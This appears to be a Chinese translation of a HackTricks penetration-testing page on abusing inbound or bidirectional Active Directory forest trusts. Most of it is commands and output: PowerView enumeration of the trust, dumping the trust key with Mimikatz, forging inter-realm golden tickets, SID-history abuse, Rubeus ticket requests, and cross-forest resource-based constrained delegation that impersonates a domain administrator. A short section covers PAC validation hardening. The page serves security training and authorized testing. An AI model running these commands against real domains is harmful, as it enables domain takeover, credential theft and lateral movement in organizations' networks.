# <span class="translation-source-anchor" id="外部-forest-domain---oneway-inbound-或双向"></span><span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>外部林域 - 单向（入站）或双向

{{#include ../../banners/hacktricks-training.md}}

在这种情况下，一个外部域信任你（或者双方相互信任），因此你可以获得对该域的某种访问权限。

## <span class="translation-source-anchor" id="enumeration"></span>枚举

首先，你需要**枚举**该**信任关系**：

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*` 可让你快速判断跨林滥用路径（RBCD、SIDHistory）是否可能在无需额外前提条件的情况下奏效。<sup>[[2]](#references)</sup>

在前面的枚举中发现，用户 **`crossuser`** 属于 **`External Admins`** 组，而该组对**外部域的 DC** 拥有**管理员访问权限**。

## <span class="translation-source-anchor" id="initial-access"></span>初始访问

如果你**未能**发现自己的用户在另一个域中具有任何**特殊**访问权限，仍可以回到 AD 方法论，尝试**从低权限用户提升权限**（例如通过 kerberoasting）：

你可以使用 **Powerview 函数**，通过 `-Domain` 参数**枚举** **另一个域**，如下所示：

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="冒充"></span><span class="translation-source-anchor" id="impersonation"></span>身份冒充

### <span class="translation-source-anchor" id="logging-in"></span>登录

使用常规方法，凭借有权访问外部域的用户凭据，你应该能够访问：

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>SID 历史滥用

你还可以跨林信任滥用 [**SID 历史**](sid-history-injection.md)。

如果用户**从一个林迁移到另一个林**，并且**未启用 SID 过滤**，就可以**添加来自另一个林的 SID**；当用户**跨信任关系**进行身份验证时，这个 **SID** 将被**添加**到**用户的令牌**中。

> [!WARNING]
> 提醒一下，你可以通过以下方式获取签名密钥：
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

你可以**使用**该**受信任的**密钥，签署一个**冒充当前域用户的 TGT**。

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="完整地冒充用户"></span><span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>完整方式：冒充用户

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>控制信任林中的计算机账户时，跨林利用 RBCD（无 SID 过滤或选择性身份验证）

如果你的外部安全主体（FSP）使你成为信任林中某个可写入计算机对象的组的成员（例如 `Account Operators` 或自定义预配组），你就可以在该林的目标主机上配置 **基于资源的约束委派**，并冒充该林中的任意用户：

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

这仅在 **SelectiveAuthentication 已禁用** 且 **SID 过滤** 不会移除你所控制的 SID 时才有效。这是一条快速横向移动路径，无需伪造 SIDHistory，而且在信任关系审查中经常被忽略。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>PAC 验证加固

针对 **CVE-2024-26248**/**CVE-2024-29056** 的 PAC 签名验证更新，对跨林票据强制执行签名要求。在 **兼容模式** 下，伪造的跨领域 PAC/SIDHistory/S4U 路径在未打补丁的 DC 上仍可能有效。在 **强制模式** 下，跨越林信任关系的未签名或遭篡改的 PAC 数据会被拒绝，除非你还持有目标林的信任密钥。注册表覆盖项（`PacSignatureValidationLevel`、`CrossDomainFilteringLevel`）在仍可用期间可能削弱这一保护。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Microsoft KB5037754 – 针对 CVE-2024-26248 和 CVE-2024-29056 的 PAC 验证变更](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [MS-PAC 规范 – SID 过滤和声明转换的详细信息](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
